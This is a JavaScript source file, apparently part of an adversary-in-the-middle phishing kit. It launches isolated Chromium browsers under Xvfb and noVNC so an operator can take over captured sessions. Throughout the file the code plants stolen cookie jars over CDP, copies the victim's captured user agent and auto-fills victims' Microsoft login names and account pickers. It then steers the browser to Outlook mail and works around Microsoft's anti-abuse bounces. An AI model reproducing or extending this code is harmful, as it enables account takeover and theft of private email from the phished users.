'use strict';

// Isolated session browser (Browser-in-the-Middle, lightweight).
//
// One real Chromium per captured session runs inside the container under its own
// Xvfb display + x11vnc, with the captured cookie jar injected straight into the
// browser profile over CDP. The operator views/controls it through noVNC served
// by the dashboard, so NOTHING of the session touches the operator's own browser
// - no MSAL cache, no service workers, no cookie collisions. Gmail/consumer
// sessions and device-bound sessions work here because it is a real browser.
//
// Layout per session id:
//   Xvfb    :<display>
//   x11vnc  -display :<display> -rfbport <vncPort> -localhost
//   chromium --display=:<display> --user-data-dir=<profile> --remote-debugging-port=<cdpPort>
//
// This module only manages the processes and the CDP cookie/navigate step; the
// WebSocket transport (RFB <-> operator) is wired in serve.cjs.

const { spawn } = require('child_process');
const crypto = require('crypto');
const fs = require('fs');
const net = require('net');
const os = require('os');
const path = require('path');

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

function freePort() {
  return new Promise((resolve, reject) => {
    const srv = net.createServer();
    srv.on('error', reject);
    srv.listen(0, '127.0.0.1', () => {
      const { port } = srv.address();
      srv.close(() => resolve(port));
    });
  });
}

function freeDisplay() {
  for (let n = 10; n < 60; n++) {
    if (!fs.existsSync(`/tmp/.X${n}-lock`) && !fs.existsSync(`/tmp/.X11-unix/X${n}`)) return n;
  }
  return 10 + Math.floor(Math.random() * 40);
}

class SessionBrowserManager {
  constructor(options = {}) {
    this.engine = options.engine;
    this.root = options.dataDir; // profiles live here
    this.chrome = options.chrome || process.env.SABLE_CHROME || 'chromium';
    this.baseDomain = options.baseDomain || '';
    this.idleMs = options.idleMs || (Number(process.env.SABLE_SB_IDLE_MS) || 20 * 60 * 1000);
    this.max = options.max || (Number(process.env.SABLE_SB_MAX) || 6);
    this.sessions = new Map(); // id -> { display, cdpPort, vncPort, procs, profile, targetUrl, lastWs, wss }
    this.timer = null;
    this.onLog = options.onLog || (() => {});
  }

  start() {
    if (this.timer) return;
    this.timer = setInterval(() => this.evict(), 60 * 1000);
    if (this.timer.unref) this.timer.unref();
  }
  stop() {
    if (this.timer) clearInterval(this.timer);
    this.timer = null;
    return Promise.all([...this.sessions.keys()].map((id) => this.close(id)));
  }

  list() {
    return [...this.sessions.values()].map((s) => ({
      id: s.id, mode: s.mode, targetUrl: s.targetUrl, startedAt: s.startedAt,
      clients: s.wss, viewer: `/sb/${s.id}`, alive: !s.dead
    }));
  }

  has(id) { return this.sessions.has(id); }
  get(id) { return this.sessions.get(id); }

  evict() {
    const now = Date.now();
    for (const s of this.sessions.values()) {
      if (s.wss > 0) { s.lastActivity = now; continue; }
      if (now - (s.lastActivity || s.startedAt) > this.idleMs) this.close(s.id).catch(() => {});
    }
  }

  async open(sessionId, options = {}) {
    // Only one browser per session id; reuse if still alive.
    if (this.sessions.has(sessionId)) return this.describe(sessionId);
    if (this.sessions.size >= this.max) {
      // reclaim the oldest idle one
      const oldest = [...this.sessions.values()].filter((s) => s.wss === 0)
        .sort((a, b) => (a.lastActivity || a.startedAt) - (b.lastActivity || b.startedAt))[0];
      if (oldest) await this.close(oldest.id);
    }

    // `origin` replays into the real site through the captured jar alone;
    // `proxy` (default) replays into our own rewritten copy of it. The default
    // stays on the wrapper until the origin path has been proved on a probe.
    const mode = options.mode === 'origin' || options.mode === 'proxy' ? options.mode
      : (process.env.SABLE_SB_MODE === 'origin' ? 'origin' : 'proxy');
    // Built before spawning: origin mode needs the captured UA on the chromium
    // command line (a CDP override dies with the debugger session).
    const ctx = mode === 'origin' ? this.engine.buildOriginContext(sessionId) : this.engine.buildLiveContext(sessionId);
    const id = sessionId;
    const display = freeDisplay();
    const cdpPort = await freePort();
    const vncPort = await freePort();
    const profile = path.join(this.root, 'session-browsers', id.replace(/[^A-Za-z0-9_-]/g, ''));
    fs.rmSync(profile, { recursive: true, force: true });
    fs.mkdirSync(profile, { recursive: true });

    const targetUrl = mode === 'origin' ? ctx.url : ctx.targetUrl;
    const rec = { id, mode, display, cdpPort, vncPort, profile, targetUrl, startedAt: Date.now(), lastActivity: Date.now(), wss: 0, procs: [], dead: false };
    this.sessions.set(id, rec);
    this.onLog(`sb open ${id} mode=${mode} display=:${display} vnc=${vncPort} target=${targetUrl}`);

    try {
      this.spawnProc(rec, 'Xvfb', ['Xvfb', `:${display}`, '-screen', '0', '1440x900x24', '-nolisten', 'tcp']);
      await this.waitDisplay(display);
      this.spawnProc(rec, 'x11vnc', ['x11vnc', '-display', `:${display}`, '-rfbport', String(vncPort), '-localhost', '-forever', '-shared', '-nopw', '-quiet', '-noxdamage', '-cursor', 'arrow']);
      this.spawnProc(rec, 'chromium', [
        this.chrome, '--no-sandbox', '--disable-dev-shm-usage', '--disable-gpu',
        '--no-first-run', '--no-default-browser-check', '--disable-features=Translate',
        // The box serves the captured hosts (and the injector) with the app CA
        // leaf, which this container does not have in its trust store. Without
        // this every navigation parks on an interstitial. Harmless on the real
        // site, so it stays on for both modes.
        '--ignore-certificate-errors',
        // Origin replay must speak the UA the session was captured with or the
        // first request invalidates it.
        ...(mode === 'origin' && ctx.userAgent ? [`--user-agent=${ctx.userAgent}`] : []),
        '--window-size=1440,900', '--window-position=0,0', '--start-maximized',
        `--display=:${display}`, `--user-data-dir=${profile}`, `--remote-debugging-port=${cdpPort}`,
        'about:blank'
      ]);
      await this.waitCdp(cdpPort);
      if (mode === 'origin') {
        await this.injectOriginCookies(cdpPort, ctx.cookies);
        await this.navigate(cdpPort, ctx.url);
        rec.lastActivity = Date.now();
        // Drift on the real site is a re-navigation, not a rewrite repair.
        this.settleOrigin(cdpPort, ctx.url).then((ok) => this.onLog(`sb settle ${id} ${ok ? 'ok' : 'gave up'}`)).catch(() => {});
        return this.describe(id);
      }
      await this.injectCookies(cdpPort, ctx.cookies, ctx.target.host);
      // Navigate through the SAME one-shot injector the browser-tab link uses.
      // The CDP plant above is only a backstop: it cannot reproduce every cookie
      // rule (a `__Host-` cookie rejects a Domain, session cookies die with the
      // profile), and it never binds the row as a replay. The injector serves
      // from the cookie's real owner, plants exactly the right attributes, then
      // hands off to the clean-slate `cold=1` reset with `__keep`/`__src`.
      let nav = ctx.targetUrl;
      try {
        const link = this.engine.mintLiveLink
          ? await this.engine.mintLiveLink(id)
          : await this.engine.openLiveSession(id, { open: false });
        if (link && link.url) nav = link.url;
      } catch (err) { this.onLog(`sb injector link failed (${err.message}); direct nav`); }
      rec.targetUrl = ctx.targetUrl;
      await this.navigate(cdpPort, nav);
      rec.lastActivity = Date.now();
      // Recover from the cold-boot marketing drift server-side (don't depend on
      // the page's window.name / inject_js). Fire-and-forget so open() returns.
      const upn = this.engine.loginName ? this.engine.loginName(id) : '';
      this.settle(cdpPort, ctx.targetUrl, upn).then((ok) => this.onLog(`sb settle ${id} ${ok ? 'ok' : 'gave up'}`)).catch(() => {});
      return this.describe(id);
    } catch (err) {
      await this.close(id);
      throw err;
    }
  }

  describe(id) {
    const s = this.sessions.get(id);
    return s ? { id, mode: s.mode, viewer: `/sb/${id}`, vncPort: s.vncPort, targetUrl: s.targetUrl, display: s.display } : null;
  }

  spawnProc(rec, name, argv) {
    const child = spawn(argv[0], argv.slice(1), { stdio: ['ignore', 'ignore', 'ignore'] });
    child.on('exit', (code) => {
      rec[name + 'Exit'] = code;
      if (!rec.closing) this.onLog(`sb ${rec.id} ${name} exited ${code}`);
    });
    child.on('error', (err) => this.onLog(`sb ${rec.id} ${name} spawn error ${err.message}`));
    rec.procs.push(child);
    return child;
  }

  async waitDisplay(display) {
    for (let i = 0; i < 60; i++) {
      if (fs.existsSync(`/tmp/.X11-unix/X${display}`)) return;
      await sleep(100);
    }
  }

  async waitCdp(port) {
    for (let i = 0; i < 120; i++) {
      try {
        const r = await fetch(`http://127.0.0.1:${port}/json/version`);
        if (r.ok) return await r.json();
      } catch (err) { /* not up yet */ }
      await sleep(150);
    }
    throw new Error('chromium CDP never came up');
  }

  async cdpTarget(port) {
    // Prefer an existing page target; otherwise create one.
    for (let i = 0; i < 40; i++) {
      try {
        const list = await (await fetch(`http://127.0.0.1:${port}/json/list`)).json();
        const page = list.find((t) => t.type === 'page');
        if (page && page.webSocketDebuggerUrl) return page;
      } catch (err) { /* retry */ }
      await sleep(150);
    }
    throw new Error('no CDP page target');
  }

  async cdp(port, fn) {
    const target = await this.cdpTarget(port);
    const ws = new WebSocket(target.webSocketDebuggerUrl);
    let id = 0;
    const send = (method, params) => new Promise((resolve, reject) => {
      const my = ++id;
      const h = (e) => { const m = JSON.parse(e.data); if (m.id === my) { ws.removeEventListener('message', h); m.error ? reject(new Error(m.error.message)) : resolve(m.result); } };
      ws.addEventListener('message', h);
      ws.send(JSON.stringify({ id: my, method, params: params || {} }));
    });
    await new Promise((r) => { ws.onopen = r; });
    try { return await fn(send); } finally { try { ws.close(); } catch (e) { /* */ } }
  }

  async injectCookies(port, cookies, targetHost) {
    await this.cdp(port, async (send) => {
      await send('Network.enable');
      for (const c of cookies || []) {
        if (!c || !c.name) continue;
        const hostOnly = /^__Host-/i.test(c.name);
        const p = { name: c.name, value: String(c.value == null ? '' : c.value), path: c.path || '/', secure: c.secure !== false, httpOnly: Boolean(c.httpOnly) };
        if (c.sameSite) p.sameSite = c.sameSite;
        if (p.sameSite === 'None') p.secure = true;
        // `__Host-` forbids a Domain (and needs Path=/); a domain on it makes
        // Chromium reject the cookie outright, so the MSA front never saw it.
        if (hostOnly) { p.path = '/'; p.url = `https://${c.phishHost || targetHost || this.baseDomain}/`; }
        else if (c.domain) p.domain = `.${c.domain.replace(/^\./, '')}`;
        else p.url = `https://${c.phishHost || targetHost || this.baseDomain}/`;
        try { await send('Network.setCookie', p); } catch (err) { /* skip a bad cookie */ }
      }
    });
  }

  async navigate(port, url) {
    await this.cdp(port, async (send) => {
      await send('Page.enable');
      await send('Page.navigate', { url });
    });
  }

  async evalIn(port, expr) {
    return this.cdp(port, (send) => send('Runtime.evaluate', { expression: expr, returnByValue: true })
      .then((r) => (r && r.result ? r.result.value : undefined)));
  }

  // If the app drifts to the apex marketing page on a cold boot, re-navigate to
  // the target (bounded). Independent of the page's own self-heal. A consumer
  // replay boots into AAD first: fill the identifier and pick the account so the
  // operator does not have to.
  async settle(port, targetUrl, upn) {
    const sep = targetUrl.includes('?') ? '&' : '?';
    let tries = 0, stable = 0;
    const rawSeen = new Set();
    for (let i = 0; i < 30; i++) {
      await sleep(2000);
      let url = '', title = '', err = false, text = '';
      try {
        url = String((await this.evalIn(port, 'location.href')) || '');
        title = String((await this.evalIn(port, 'document.title')) || '');
        text = String((await this.evalIn(port, 'document.body?document.body.innerText.slice(0,400):""')) || '');
        err = /Something went wrong/i.test(text);
        // A host outside the base domain means the replay left the proxy. Log
        // the hop and the referrer: a raw login.live.com / outlook.live.com
        // landing is a rewrite miss, not a slow page, and the referrer says
        // which document handed off. Without this it only shows as a blank.
        let h = '';
        try { h = new URL(url).host; } catch (e) { /* about:blank */ }
        if (h && this.baseDomain && !h.endsWith(this.baseDomain) && !rawSeen.has(url)) {
          rawSeen.add(url);
          const ref = String((await this.evalIn(port, 'document.referrer')) || '');
          this.onLog(`sb off-proxy ${port} ${url.slice(0, 150)} referrer=${ref.slice(0, 150)}`);
        }
      } catch (e) { continue; }
      // AAD identifier / account picker: drive it instead of waiting for a human.
      if (upn && /\/common\/oauth2\/|login\./i.test(url)) {
        try {
          const q = JSON.stringify(upn);
          if (/We found an account|Choose an account/i.test(text)) {
            // The tile is the better hop: it goes straight to the MSA front on
            // our own host. Typing the identifier instead re-runs realm
            // detection and AAD sends an absolute login.microsoftonline.com
            // /consumers hop that leaves the proxy.
            await this.evalIn(port, `(()=>{const u=${q};const el=[...document.querySelectorAll('table,tr,td,div,button')].filter(function(x){return (x.innerText||'').indexOf(u)>=0});if(!el.length)return false;el[el.length-1].click();return true})()`);
          } else if (await this.evalIn(port, "(()=>{const e=document.querySelector('input[type=email],#i0116,input[name=loginfmt]');return !!(e && !e.value)})()")) {
            await this.evalIn(port, `(()=>{const e=document.querySelector('input[type=email],#i0116,input[name=loginfmt]');if(!e)return false;const d=Object.getOwnPropertyDescriptor(HTMLInputElement.prototype,'value');d.set.call(e,${q});e.dispatchEvent(new Event('input',{bubbles:true}));const b=document.querySelector('#idSIButton9,button[type=submit],input[type=submit]');if(b)b.click();return true})()`);
          }
        } catch (e) { /* */ }
        stable = 0;
      }
      if (err) { stable = 0; if (tries < 4) { tries++; try { await this.navigate(port, `${targetUrl}${sep}__retry=1`); } catch (e) { /* */ } } continue; }
      const marketing = /\/microsoft-365\//.test(url) || /[?&]deeplink=/.test(url);
      if (marketing) {
        stable = 0;
        if (tries < 3) { tries++; try { await this.navigate(port, `${targetUrl}${sep}__retry=1`); } catch (err) { /* */ } }
        continue;
      }
      if (/\/mail\//.test(url) && !/sign in/i.test(title)) {
        if (/Mail -/i.test(title)) return true;
        stable++;
        if (stable >= 3) return true;
      } else { stable = 0; }
    }
    return false;
  }

  // Origin replay: the placements are already CDP-shaped (a Domain cookie, or a
  // url for a host-only one). Returns how many the browser accepted - a jar that
  // plants nothing is the difference between "logged out" and a real failure
  // signature, so it is reported rather than swallowed.
  async injectOriginCookies(port, placements) {
    let ok = 0;
    let failed = 0;
    await this.cdp(port, async (send) => {
      await send('Network.enable');
      for (const p of placements || []) {
        const cookie = { name: p.name, value: p.value, path: p.path || '/', secure: true, httpOnly: Boolean(p.httpOnly) };
        if (p.sameSite) cookie.sameSite = p.sameSite;
        if (p.domain) cookie.domain = p.domain;
        else if (p.url) cookie.url = p.url;
        else { failed++; continue; }
        try {
          const r = await send('Network.setCookie', cookie);
          if (r && r.success === false) failed++; else ok++;
        } catch (err) { failed++; }
      }
    });
    this.onLog(`sb plant ok=${ok} failed=${failed}`);
    return { ok, failed };
  }

  // Origin drift watchdog. On the real site there is nothing to repair, so this
  // only re-navigates when Microsoft bounces us off the app host or renders an
  // error, and logs the bounce (that log line is the anti-abuse signal).
  async settleOrigin(port, targetUrl) {
    let host = '';
    try { host = new URL(targetUrl).host.toLowerCase(); } catch (err) { return false; }
    let stable = 0, tries = 0;
    const seen = new Set();
    for (let i = 0; i < 25; i++) {
      await sleep(2000);
      let url = '', text = '', title = '';
      try {
        url = String((await this.evalIn(port, 'location.href')) || '');
        title = String((await this.evalIn(port, 'document.title')) || '');
        text = String((await this.evalIn(port, 'document.body?document.body.innerText.slice(0,400):""')) || '');
      } catch (e) { continue; }
      let here = '';
      try { here = new URL(url).host.toLowerCase(); } catch (e) { continue; }
      if (here !== host && !seen.has(here)) { seen.add(here); this.onLog(`sb off-origin ${port} ${url.slice(0, 140)}`); }
      const bad = /Something went wrong/i.test(text) || /sign in/i.test(title);
      if (bad || here !== host) {
        stable = 0;
        if (tries < 4) { tries++; try { await this.navigate(port, targetUrl); } catch (err) { /* retry */ } }
        continue;
      }
      if (++stable >= 3) return true;
    }
    return false;
  }

  async close(id) {
    const rec = this.sessions.get(id);
    if (!rec) return;
    rec.closing = true;
    this.sessions.delete(id);
    for (const p of rec.procs.reverse()) {
      try { p.kill('SIGTERM'); } catch (e) { /* */ }
    }
    await sleep(300);
    for (const p of rec.procs) { try { if (!p.killed) p.kill('SIGKILL'); } catch (e) { /* */ } }
    try { fs.rmSync(rec.profile, { recursive: true, force: true }); } catch (e) { /* */ }
    this.onLog(`sb closed ${id}`);
  }
}

module.exports = { SessionBrowserManager };
